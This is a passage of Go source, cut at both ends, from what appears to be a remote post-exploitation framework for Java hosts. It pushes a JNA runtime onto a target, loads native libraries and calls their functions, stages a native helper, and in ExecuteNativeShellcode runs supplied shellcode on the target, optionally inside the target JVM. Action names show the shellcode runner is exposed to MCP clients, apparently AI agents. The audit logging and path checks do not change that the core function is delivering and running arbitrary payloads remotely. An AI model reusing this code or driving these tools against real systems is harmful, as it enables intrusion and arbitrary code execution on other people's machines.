	return fmt.Sprint(v)
}

func parseJNAReturnValue(retType, raw string) any {
	switch retType {
	case "void":
		return "void"
	case "int8", "uint8", "byte", "int16", "uint16", "short", "int32", "int", "uint32", "int64", "long":
		if iv, err := strconv.ParseInt(strings.TrimSpace(raw), 10, 64); err == nil {
			return iv
		}
		return raw
	case "uint64":
		if uv, err := strconv.ParseUint(strings.TrimSpace(raw), 10, 64); err == nil {
			return uv
		}
		return raw
	case "float", "double":
		if fv, err := strconv.ParseFloat(strings.TrimSpace(raw), 64); err == nil && !math.IsNaN(fv) && !math.IsInf(fv, 0) {
			return fv
		}
		return raw
	case "bool", "boolean":
		low := strings.ToLower(strings.TrimSpace(raw))
		if low == "true" || low == "1" {
			return true
		}
		if low == "false" || low == "0" {
			return false
		}
		return raw
	default:
		return raw
	}
}

func formatJNAOutUTF8Preview(raw []byte, maxBytes int) string {
	if len(raw) == 0 {
		return ""
	}
	preview := raw
	if nul := bytes.IndexByte(preview, 0); nul >= 0 {
		preview = preview[:nul]
	}
	if len(preview) == 0 {
		return ""
	}
	if maxBytes > 0 && len(preview) > maxBytes {
		cut := maxBytes
		for cut > 0 && !utf8.RuneStart(preview[cut]) {
			cut--
		}
		preview = preview[:cut]
	}
	return strings.ToValidUTF8(string(preview), "\uFFFD")
}

func (s *Service) invokeJavaJNACallOnce(
	ctx context.Context,
	actor Actor,
	siteID string,
	actName string,
	authScope *store.ActivityAuthScope,
	in JavaJNANativeInput,
) (*JavaExecEnvelope, error) {
	library := strings.TrimSpace(in.Library)
	symbol := strings.TrimSpace(in.Symbol)
	if library == "" {
		return nil, &javaexec.Error{Code: "invalid_argument", Message: "library is required for call_once"}
	}
	if symbol == "" {
		return nil, &javaexec.Error{Code: "invalid_argument", Message: "symbol is required for call_once"}
	}

	allowedRoots := allowedRootsFromScope(authScope)
	stagingPath := strings.TrimSpace(in.StagingPath)
	if stagingPath != "" && len(allowedRoots) > 0 {
		if cerr := javaexec.CheckAllowedRoots(stagingPath, allowedRoots); cerr != nil {
			s.logActivityWithDetails(ctx, actor, actName, siteID, stagingPath, "deny", "path_not_allowed", &store.ActivityDetails{
				Summary:    "JNA call_once staging_path denied outside allowed_roots",
				TargetPath: stagingPath,
				Params:     map[string]any{"action": "call_once", "library": library, "symbol": symbol, "staging_path": stagingPath},
				AuthScope:  authScope,
				Result:     errorResultDetails(cerr),
				HighRisk:   true,
			})
			return nil, cerr
		}
	}
	if len(allowedRoots) > 0 && javaexec.IsSharedLibraryOrPathLike(library) {
		if cerr := javaexec.CheckAllowedRoots(library, allowedRoots); cerr != nil {
			s.logActivityWithDetails(ctx, actor, actName, siteID, library, "deny", "path_not_allowed", &store.ActivityDetails{
				Summary:    "JNA call_once library path denied outside allowed_roots",
				TargetPath: library,
				Params:     map[string]any{"action": "call_once", "library": library, "symbol": symbol},
				AuthScope:  authScope,
				Result:     errorResultDetails(cerr),
				HighRisk:   true,
			})
			return nil, cerr
		}
	}

	retType := normalizeJNAArgType(in.ReturnType)
	if retType == "" {
		retType = "void"
	}

	type parsedArg struct {
		index int
		typ   string
		value any
		size  int64
		wide  bool
	}
	parsedArgs := make([]parsedArg, len(in.NativeArgs))
	var totalOutBytes int64
	for i, a := range in.NativeArgs {
		t := normalizeJNAArgType(a.Type)
		if t == "" {
			return nil, &javaexec.Error{Code: "invalid_argument", Message: fmt.Sprintf("args[%d].type is required", i)}
		}
		if t == "out_buffer" || t == "out_string" {
			if a.Size < 1 || a.Size > maxJNACallOnceOutBufferBytes {
				return nil, &javaexec.Error{
					Code:    "invalid_argument",
					Message: fmt.Sprintf("args[%d].size must be between 1 and %d for %s", i, maxJNACallOnceOutBufferBytes, t),
				}
			}
			if t == "out_string" && a.Wide && a.Size < 4 {
				return nil, &javaexec.Error{
					Code:    "invalid_argument",
					Message: fmt.Sprintf("args[%d].size must be at least 4 when wide=true for out_string", i),
				}
			}
			totalOutBytes += a.Size
			if totalOutBytes > maxJNACallOnceTotalOutBytes {
				return nil, &javaexec.Error{
					Code:    "allocation_limit_exceeded",
					Message: fmt.Sprintf("total out parameter allocation %d exceeds %d byte call_once limit", totalOutBytes, maxJNACallOnceTotalOutBytes),
				}
			}
		}
		parsedArgs[i] = parsedArg{
			index: i,
			typ:   t,
			value: a.Value,
			size:  a.Size,
			wide:  a.Wide,
		}
	}

	targetSummary := library + "!" + symbol
	reqSummary := map[string]any{
		"action":             "call_once",
		"library":            library,
		"symbol":             symbol,
		"return_type":        retType,
		"capture_last_error": in.CaptureLastError,
		"arg_count":          len(parsedArgs),
	}
	if stagingPath != "" {
		reqSummary["staging_path"] = stagingPath
	}

	trace := newPluginRunTrace()
	trace.add("prepare", "info", "Preparing one-shot JNA native call "+targetSummary, reqSummary)

	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, 45*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, targetSummary, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JNA call_once denied",
			Params:    reqSummary,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess

	started := time.Now()
	var hostID string
	var cacheHit bool
	autoInstalled := false

	returnErrEnvelope := func(errCode, errMsg string) (*JavaExecEnvelope, error) {
		if errCode == "path_not_allowed" {
			pErr := &javaexec.Error{Code: "path_not_allowed", Message: firstNonEmpty(errMsg, "path outside allowed_roots")}
			s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "deny", "path_not_allowed", &store.ActivityDetails{
				Summary:    "JNA call_once denied outside allowed_roots",
				TargetPath: targetSummary,
				Params:     reqSummary,
				AuthScope:  authScope,
				Result:     errorResultDetails(pErr),
				HighRisk:   true,
			})
			return nil, pErr
		}
		trace.add("error", "error", firstNonEmpty(errMsg, errCode), map[string]any{"error_code": errCode})
		env := &JavaExecEnvelope{
			Panel:         javaexec.PanelJNA,
			Action:        "call_once",
			Source:        actorSource(actor, "invoke_java_native"),
			PluginID:      javaexec.JNAPluginID,
			LayerID:       javaexec.JNAAdapterLayerID,
			PluginVer:     javaexec.JNAPluginVer,
			RunID:         trace.runID,
			HostID:        hostID,
			Status:        "error",
			TargetSummary: targetSummary,
			CacheHit:      cacheHit,
			DurationMS:    time.Since(started).Milliseconds(),
			ErrorCode:     errCode,
			ErrorMessage:  errMsg,
			Data: map[string]any{
				"ok":             false,
				"library":        library,
				"symbol":         symbol,
				"return_type":    retType,
				"auto_installed": autoInstalled,
				"error_code":     errCode,
				"error_message":  errMsg,
			},
			Logs: trace.logs(),
		}
		s.persistJavaExecHistory(site.ID, env, reqSummary)
		s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "allow", errCode, &store.ActivityDetails{
			Summary:   "JNA call_once failed on " + targetSummary,
			Params:    reqSummary,
			AuthScope: authScope,
			Result:    map[string]any{"status": "error", "error_code": errCode, "error_message": errMsg, "auto_installed": autoInstalled},
			HighRisk:  true,
		})
		return env, nil
	}

	callJNA := func(layerArgs map[string]any, timeoutMS uint32) (*session.PluginExecResponse, map[string]string, error) {
		applyAllowedRootsArg(layerArgs, allowedRoots)
		r, rerr := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, layerArgs, timeoutMS)
		if rerr != nil {
			return nil, nil, rerr
		}
		m := ntlvStringMap(r.Data)
		if hid := strings.TrimSpace(m["host_id"]); hid != "" {
			hostID = hid
		}
		if m["layer_cache_hit"] == "1" {
			cacheHit = true
		}
		return r, m, nil
	}

	// Step 1: Check JNA status and auto-install if needed.
	stResp, stMap, err := callJNA(map[string]any{"action": []byte("status")}, 15000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary: "JNA call_once status RPC failed", Params: reqSummary, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true,
		})
		return nil, err
	}
	if !stResp.OK || stMap["ok"] == "0" {
		return returnErrEnvelope(
			firstNonEmpty(stResp.ErrorCode, stMap["error_code"], "jna_status_failed"),
			firstNonEmpty(stResp.ErrorMessage, stMap["error_message"], "failed to query JNA status"),
		)
	}
	if stMap["installed"] == "1" {
		if len(allowedRoots) > 0 {
			if existingDir := firstNonEmpty(stMap["extract_dir"], stMap["staging_dir"]); existingDir != "" {
				if cerr := javaexec.CheckAllowedRoots(existingDir, allowedRoots); cerr != nil {
					return returnErrEnvelope("path_not_allowed", cerr.Error())
				}
			}
		}
	} else {
		if in.AutoInstall != nil && !*in.AutoInstall {
			return returnErrEnvelope("jna_not_installed", "JNA runtime is not installed and auto_install is false")
		}
		probe, perr := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, stagingPath, allowedRoots)
		if perr != nil {
			if code, ok := javaexec.IsErrorCode(perr); ok {
				return returnErrEnvelope(code, perr.Error())
			}
			return nil, perr
		}
		jarBytes, platID, _, jerr := assets.ResolveSlimJNAJar(probe["os_name"], probe["os_arch"])
		if jerr != nil {
			return returnErrEnvelope("unsupported_platform", jerr.Error())
		}
		trace.add("artifact", "info", "Auto-installing slim JNA runtime for "+platID, map[string]any{"platform_id": platID, "size_bytes": len(jarBytes)})
		installArgs := map[string]any{
			"action":      []byte("install"),
			"platform_id": []byte(platID),
		}
		if len(jarBytes) > javaexec.MaxJARInlineBytes {
			uid, uerr := s.uploadChunkedToHost(reqCtx, site, keys, pc, "jna", jarBytes, 20000)
			if uerr != nil {
				return nil, uerr
			}
			installArgs["upload_id"] = []byte(uid)
		} else {
			installArgs["jna_jar_bytes"] = jarBytes
		}
		if stagingPath != "" {
			installArgs["staging_dir"] = []byte(stagingPath)
		} else if probe["staging_dir"] != "" {
			installArgs["staging_dir"] = []byte(probe["staging_dir"])
		}
		instResp, instMap, ierr := callJNA(installArgs, 30000)
		if ierr != nil {
			return nil, ierr
		}
		if !instResp.OK || instMap["ok"] == "0" {
			return returnErrEnvelope(
				firstNonEmpty(instResp.ErrorCode, instMap["error_code"], "jna_install_failed"),
				firstNonEmpty(instResp.ErrorMessage, instMap["error_message"], "JNA auto_install failed"),
			)
		}
		autoInstalled = true
	}

	// Step 2: Register deferred cleanup BEFORE allocating any handles so all temporary
	// memory blocks, function handles, and library handles are freed on every exit path.
	var loadedLibID string
	var allocatedMemIDs []string
	defer func() {
		if len(allocatedMemIDs) == 0 && loadedLibID == "" {
			return
		}
		cleanCtx, cleanCancel := context.WithTimeout(context.Background(), 10*time.Second)
		defer cleanCancel()
		for _, memID := range slices.Backward(allocatedMemIDs) {
			freeArgs := map[string]any{
				"action": []byte("free"),
				"mem_id": []byte(memID),
			}
			applyAllowedRootsArg(freeArgs, allowedRoots)
			_, _ = s.invokeJavaExecHostLayer(cleanCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, freeArgs, 10000)
		}
		if loadedLibID != "" {
			relArgs := map[string]any{
				"action": []byte("release_library"),
				"lib_id": []byte(loadedLibID),
			}
			applyAllowedRootsArg(relArgs, allowedRoots)
			_, _ = s.invokeJavaExecHostLayer(cleanCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, relArgs, 10000)
		}
	}()

	// Step 3: Load target library (normalize bare "libc" -> "c" for cross-platform JNA resolution).
	wireLib := library
	if strings.EqualFold(wireLib, "libc") {
		wireLib = "c"
	}
	loadResp, loadMap, err := callJNA(map[string]any{
		"action":  []byte("load_library"),
		"library": []byte(wireLib),
	}, 20000)
	if err != nil {
		return nil, err
	}
	if !loadResp.OK || loadMap["ok"] == "0" {
		return returnErrEnvelope(
			firstNonEmpty(loadResp.ErrorCode, loadMap["error_code"], "jna_load_library_failed"),
			firstNonEmpty(loadResp.ErrorMessage, loadMap["error_message"], "failed to load native library: "+library),
		)
	}
	loadedLibID = strings.TrimSpace(loadMap["lib_id"])
	if loadedLibID == "" {
		return returnErrEnvelope("jna_load_library_failed", "load_library did not return lib_id")
	}

	// Step 4: Resolve exported symbol.
	fnArgs := map[string]any{
		"action": []byte("get_function"),
		"lib_id": []byte(loadedLibID),
		"symbol": []byte(symbol),
	}
	if in.CallFlags != 0 {
		fnArgs["call_flags"] = []byte(strconv.Itoa(in.CallFlags))
	}
	fnResp, fnMap, err := callJNA(fnArgs, 15000)
	if err != nil {
		return nil, err
	}
	if !fnResp.OK || fnMap["ok"] == "0" {
		return returnErrEnvelope(
			firstNonEmpty(fnResp.ErrorCode, fnMap["error_code"], "jna_symbol_not_found"),
			firstNonEmpty(fnResp.ErrorMessage, fnMap["error_message"], "failed to resolve symbol: "+symbol),
		)
	}
	fnID := strings.TrimSpace(fnMap["fn_id"])
	if fnID == "" {
		return returnErrEnvelope("jna_symbol_not_found", "get_function did not return fn_id")
	}

	// Step 5: Allocate output buffers and build native_args.
	type outAllocSpec struct {
		index int
		typ   string
		size  int64
		wide  bool
		memID string
	}
	var outSpecs []outAllocSpec
	nativeArgs := make([]any, 0, len(parsedArgs))
	for _, a := range parsedArgs {
		if a.typ == "out_buffer" || a.typ == "out_string" {
			allocResp, allocMap, aerr := callJNA(map[string]any{
				"action": []byte("alloc"),
				"size":   []byte(strconv.FormatInt(a.size, 10)),
			}, 15000)
			if aerr != nil {
				return nil, aerr
			}
			if !allocResp.OK || allocMap["ok"] == "0" {
				return returnErrEnvelope(
					firstNonEmpty(allocResp.ErrorCode, allocMap["error_code"], "jna_alloc_failed"),
					firstNonEmpty(allocResp.ErrorMessage, allocMap["error_message"], "failed to allocate output buffer"),
				)
			}
			memID := strings.TrimSpace(firstNonEmpty(allocMap["mem_id"], allocMap["handle_id"]))
			if memID == "" {
				return returnErrEnvelope("jna_alloc_failed", "alloc did not return mem_id")
			}
			allocatedMemIDs = append(allocatedMemIDs, memID)
			outSpecs = append(outSpecs, outAllocSpec{
				index: a.index,
				typ:   a.typ,
				size:  a.size,
				wide:  a.wide,
				memID: memID,
			})
			nativeArgs = append(nativeArgs, map[string]any{
				"type":  []byte("pointer"),
				"value": []byte(memID),
			})
		} else {
			nativeArgs = append(nativeArgs, map[string]any{
				"type":  []byte(a.typ),
				"value": []byte(formatJNAArgValue(a.value)),
			})
		}
	}

	// Step 6: Invoke native function.
	trace.add("dispatch", "info", "Invoking native function "+targetSummary, map[string]any{
		"return_type": retType,
		"out_params":  len(outSpecs),
	})
	invArgs := map[string]any{
		"action":      []byte("invoke"),
		"fn_id":       []byte(fnID),
		"return_type": []byte(retType),
		"native_args": nativeArgs,
	}
	if in.ReturnLength > 0 {
		invArgs["return_length"] = []byte(strconv.Itoa(in.ReturnLength))
	}
	if in.CaptureLastError {
		invArgs["capture_last_error"] = []byte("1")
	}
	invResp, invMap, err := callJNA(invArgs, 30000)
	if err != nil {
		return nil, err
	}
	if !invResp.OK || invMap["ok"] == "0" {
		return returnErrEnvelope(
			firstNonEmpty(invResp.ErrorCode, invMap["error_code"], "jna_invoke_failed"),
			firstNonEmpty(invResp.ErrorMessage, invMap["error_message"], "native invoke failed"),
		)
	}

	// Step 7: Read back out_buffer / out_string parameters.
	var outParams []JavaJNAOutParam
	if len(outSpecs) > 0 {
		outParams = make([]JavaJNAOutParam, 0, len(outSpecs))
		for _, ospec := range outSpecs {
			if ospec.typ == "out_string" {
				readArgs := map[string]any{
					"action": []byte("read_string"),
					"mem_id": []byte(ospec.memID),
				}
				if ospec.wide {
					readArgs["wide"] = []byte("1")
				}
				rResp, rMap, rerr := callJNA(readArgs, 15000)
				if rerr != nil {
					return nil, rerr
				}
				if !rResp.OK || rMap["ok"] == "0" {
					return returnErrEnvelope(
						firstNonEmpty(rResp.ErrorCode, rMap["error_code"], "jna_read_failed"),
						firstNonEmpty(rResp.ErrorMessage, rMap["error_message"], "failed to read out_string"),
					)
				}
				outParams = append(outParams, JavaJNAOutParam{
					Index: ospec.index,
					Type:  "out_string",
					Size:  ospec.size,
					Value: rMap["value"],
				})
				continue
			}

			// out_buffer: read in chunks up to jnaMaxReadChunkBytes (128 KiB).
			buf := make([]byte, 0, ospec.size)
			for off := int64(0); off < ospec.size; {
				chunkLen := min(ospec.size-off, jnaMaxReadChunkBytes)
				rResp, rMap, rerr := callJNA(map[string]any{
					"action": []byte("read_memory"),
					"mem_id": []byte(ospec.memID),
					"offset": []byte(strconv.FormatInt(off, 10)),
					"length": []byte(strconv.FormatInt(chunkLen, 10)),
				}, 15000)
				if rerr != nil {
					return nil, rerr
				}
				if !rResp.OK || rMap["ok"] == "0" {
					return returnErrEnvelope(
						firstNonEmpty(rResp.ErrorCode, rMap["error_code"], "jna_read_failed"),
						firstNonEmpty(rResp.ErrorMessage, rMap["error_message"], "failed to read out_buffer"),
					)
				}
				chunk, ok := rResp.Data["data"].([]byte)
				if !ok && rMap["hex"] != "" {
					if dec, derr := hex.DecodeString(rMap["hex"]); derr == nil {
						chunk = dec
					}
				}
				buf = append(buf, chunk...)
				if len(chunk) == 0 {
					break
				}
				off += int64(len(chunk))
			}
			outParams = append(outParams, JavaJNAOutParam{
				Index:       ospec.index,
				Type:        "out_buffer",
				Size:        ospec.size,
				BytesBase64: base64.StdEncoding.EncodeToString(buf),
				Hex:         hex.EncodeToString(buf),
				UTF8Preview: formatJNAOutUTF8Preview(buf, jnaOutUTF8PreviewMaxBytes),
			})
		}
	}

	var lastErrPtr *int
	if in.CaptureLastError && strings.TrimSpace(invMap["last_error"]) != "" {
		if le, convErr := strconv.Atoi(strings.TrimSpace(invMap["last_error"])); convErr == nil {
			lastErrPtr = &le
		}
	}

	callData := JavaJNACallOnceData{
		OK:            true,
		Library:       library,
		Symbol:        symbol,
		ReturnType:    retType,
		ReturnValue:   parseJNAReturnValue(retType, invMap["result"]),
		ReturnHex:     invMap["result_hex"],
		LastError:     lastErrPtr,
		AutoInstalled: autoInstalled,
		OutParams:     outParams,
	}

	trace.add("response", "success", "Completed one-shot JNA call "+targetSummary, map[string]any{
		"return_type":    retType,
		"auto_installed": autoInstalled,
		"out_params":     len(outParams),
	})

	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJNA,
		Action:        "call_once",
		Source:        actorSource(actor, "invoke_java_native"),
		PluginID:      javaexec.JNAPluginID,
		LayerID:       javaexec.JNAAdapterLayerID,
		PluginVer:     javaexec.JNAPluginVer,
		RunID:         trace.runID,
		HostID:        hostID,
		Status:        "ok",
		TargetSummary: targetSummary,
		CacheHit:      cacheHit,
		DurationMS:    time.Since(started).Milliseconds(),
		Data:          callData,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "allow", "ok", &store.ActivityDetails{
		Summary:   "JNA call_once " + targetSummary,
		Params:    reqSummary,
		AuthScope: authScope,
		Result: map[string]any{
			"status":         "ok",
			"return_type":    retType,
			"auto_installed": autoInstalled,
			"out_params":     len(outParams),
		},
		HighRisk: true,
	})
	return env, nil
}

// ==================== Phase 4: native.loader Service Methods ====================

func (s *Service) ProbeNativeLoader(ctx context.Context, actor Actor, siteID string, in JavaNativeProbeInput) (*JavaExecEnvelope, error) {
	actName := "java.code_exec.native_probe"
	if actor.Type == "mcp" {
		actName = "mcp.inspect_java_code_exec"
	}
	memMode, err := javaexec.NormalizeMemoryLoadMode(in.MemoryLoadMode)
	if err != nil {
		return nil, err
	}
	trace := newPluginRunTrace()
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecRead, nil)
	params := map[string]any{"staging_path": in.StagingPath, "verify_helper": in.VerifyHelper, "memory_load_mode": memMode}
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.StagingPath, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native probe rejected",
			Params:    params,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
		})
		return nil, err
	}
	call, err := s.newRemotePluginClient(ctx, siteID, s.fileTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.StagingPath, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "Native probe denied", Params: params, AuthScope: authScope, Result: errorResultDetails(err)})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	allowedRoots := allowedRootsFromScope(authScope)
	probe, err := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, in.StagingPath, allowedRoots)
	if err != nil {
		code := errorCodeOf(err)
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.StagingPath, decisionForJavaExecCode(code), code, &store.ActivityDetails{
			Summary:   "Native probe platform check failed",
			Params:    params,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
		})
		return nil, err
	}
	s.maybePrestageFFMAdapter(reqCtx, site, keys, pc, probe, memMode)
	helperBin, platID, helperSHA, herr := assets.ResolveNativeHelperBinary(probe["os_name"], probe["os_arch"], "")
	layerArgs := map[string]any{
		"action":           []byte("native_probe"),
		"memory_load_mode": []byte(memMode),
	}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	if strings.TrimSpace(in.StagingPath) != "" {
		layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
	} else if probe["staging_dir"] != "" {
		layerArgs["staging_dir"] = []byte(probe["staging_dir"])
	}
	if in.VerifyHelper && herr == nil {
		layerArgs["verify_helper"] = []byte("1")
		layerArgs["helper_bytes"] = helperBin
		layerArgs["helper_sha256"] = []byte(helperSHA)
	}
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, layerArgs, 20000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.StagingPath, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native probe RPC failed",
			Params:    params,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	outData := map[string]any{}
	maps.Copy(outData, resp.Data)
	outData["helper_available"] = herr == nil
	outData["helper_platform_id"] = platID
	outData["helper_sha256_embedded"] = helperSHA
	if herr != nil {
		outData["helper_unavailable_reason"] = herr.Error()
	}
	outData["jna_status"] = probe["jna_status"]
	outData["ffm_supported"] = probe["ffm_supported"] == "1"
	outData["ffm_available"] = probe["ffm_available"] == "1" || m["ffm_available"] == "1"
	outData["memory_load_mode"] = memMode
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "native_probe_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelNative,
		Action:        "probe",
		Source:        actorSource(actor, "inspect_java_code_exec"),
		PluginID:      javaexec.NativeLoaderPluginID,
		LayerID:       javaexec.NativeHelperID,
		PluginVer:     javaexec.NativeLoaderVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: platID,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          outData,
		Logs:          trace.logs(),
	}
	s.logActivityWithDetails(ctx, actor, actName, site.ID, firstNonEmpty(in.StagingPath, platID), decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary:   "Probed isolated native loader (" + firstNonEmpty(platID, "unknown") + ")",
		Params:    params,
		AuthScope: authScope,
		Result:    map[string]any{"status": status, "platform_id": platID, "helper_available": herr == nil, "error_code": errCode},
	})
	return env, nil
}

func (s *Service) ExecuteNativeShellcode(ctx context.Context, actor Actor, siteID string, in JavaNativeShellcodeInput) (*JavaExecEnvelope, error) {
	actName := "java.code_exec.native_payload"
	if actor.Type == "mcp" {
		actName = "mcp.execute_native_shellcode"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeNativeExecute, nil)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native payload execution rejected",
			Params:    map[string]any{"payload_path": in.PayloadPath},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	mode := strings.ToLower(strings.TrimSpace(in.ExecutionMode))
	if mode == "" {
		mode = "helper"
	}
	if mode != "helper" && mode != "in_process" {
		return nil, &javaexec.Error{Code: "invalid_argument", Message: "execution_mode must be 'helper' or 'in_process'"}
	}
	if mode == "in_process" && !in.ConfirmInProcess {
		return nil, &javaexec.Error{Code: "confirmation_required", Message: "in_process shellcode requires confirm_in_process=true (runs inside target JVM process and can crash JVM)"}
	}
	declOS, declArch, declBits := javaexec.NormalizePlatformTriple(in.DeclaredOS, in.DeclaredArch, in.DeclaredBits)
	if declOS == "" || declArch == "" || declBits == "" {
		return nil, &javaexec.Error{Code: "platform_mismatch", Message: "declared_os, declared_arch, and declared_bits are required"}
	}
	memMode, err := javaexec.NormalizeMemoryLoadMode(in.MemoryLoadMode)
	if err != nil {
		return nil, err
	}
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultHelperTimeoutMS
	}
	if timeoutMS > javaexec.MaxHelperTimeoutMS {
		timeoutMS = javaexec.MaxHelperTimeoutMS
	}
	var payload []byte
	if strings.TrimSpace(in.PayloadPath) == "" {
		payload, _, err = javaexec.DecodeClassBytes(in.PayloadB64, in.PayloadHex, javaexec.MaxNativeInlineBytes)
		if err != nil {
			return nil, err
		}
	}

	trace := newPluginRunTrace()
	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(timeoutMS)*time.Millisecond+10*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "Native payload execution denied", Params: map[string]any{"payload_path": in.PayloadPath}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	allowedRoots := allowedRootsFromScope(authScope)
	probe, err := s.probeTargetPlatformForCodeExec(reqCtx, site, keys, pc, in.StagingPath, allowedRoots)
	if err != nil {
		code := errorCodeOf(err)
		s.logActivityWithDetails(ctx, actor, actName, site.ID, firstNonEmpty(in.StagingPath, in.PayloadPath), decisionForJavaExecCode(code), code, &store.ActivityDetails{
			Summary:   "Native payload target probe failed",
			Params:    map[string]any{"execution_mode": mode, "staging_path": in.StagingPath},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	tgtOS, tgtArch, tgtBits := javaexec.NormalizePlatformTriple(probe["os_name"], probe["os_arch"], probe["bits"])
	if tgtOS != declOS || tgtArch != declArch || tgtBits != declBits {
		merr := &javaexec.Error{
			Code:    "platform_mismatch",
			Message: fmt.Sprintf("declared platform %s/%s/%s does not match target %s/%s/%s", declOS, declArch, declBits, tgtOS, tgtArch, tgtBits),
		}
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", merr.Code, &store.ActivityDetails{
			Summary:   "Native payload platform mismatch",
			Params:    map[string]any{"declared_os": declOS, "declared_arch": declArch, "declared_bits": declBits},
			AuthScope: authScope,
			Result:    errorResultDetails(merr),
			HighRisk:  true,
		})
		return nil, merr
	}

	started := time.Now()
	var resp *session.PluginExecResponse
	layerID := javaexec.NativeHelperID
	if mode == "in_process" {
		layerID = javaexec.JNAAdapterLayerID
		if len(payload) == 0 {
			return nil, &javaexec.Error{Code: "invalid_argument", Message: "in_process mode requires inline payload_b64 or payload_hex"}
		}
		if probe["jna_status"] != "installed" {
			if _, ierr := s.ManageJavaJNATool(reqCtx, actor, site.ID, JavaJNARuntimeInput{
				Action:      "install",
				StagingPath: firstNonEmpty(strings.TrimSpace(in.StagingPath), probe["staging_dir"]),
			}); ierr != nil {
				return nil, ierr
			}
		}
		inProcArgs := map[string]any{
			"action":       []byte("exec_in_process_shellcode"),
			"payload":      payload,
			"entry_offset": []byte(strconv.Itoa(in.EntryOffset)),
		}
		applyAllowedRootsArg(inProcArgs, allowedRoots)
		resp, err = s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, inProcArgs, timeoutMS+4000)
	} else {
		s.maybePrestageFFMAdapter(reqCtx, site, keys, pc, probe, memMode)
		helperBin, _, helperSHA, herr := assets.ResolveNativeHelperBinary(probe["os_name"], probe["os_arch"], "")
		if herr != nil {
			nerr := &javaexec.Error{Code: "helper_not_available", Message: herr.Error()}
			s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", nerr.Code, &store.ActivityDetails{
				Summary:   "Native helper binary unavailable",
				Params:    map[string]any{"execution_mode": mode},
				AuthScope: authScope,
				Result:    errorResultDetails(nerr),
				HighRisk:  true,
			})
			return nil, nerr
		}
		layerArgs := map[string]any{
			"action":           []byte("exec_shellcode"),
			"declared_os":      []byte(declOS),
			"declared_arch":    []byte(declArch),
			"declared_bits":    []byte(declBits),
			"entry_offset":     []byte(strconv.Itoa(in.EntryOffset)),
			"timeout_ms":       []byte(strconv.FormatUint(uint64(timeoutMS), 10)),
			"memory_load_mode": []byte(memMode),
			"helper_bytes":     helperBin,
			"helper_sha256":    []byte(helperSHA),
		}
		applyAllowedRootsArg(layerArgs, allowedRoots)
		if strings.TrimSpace(in.StagingPath) != "" {
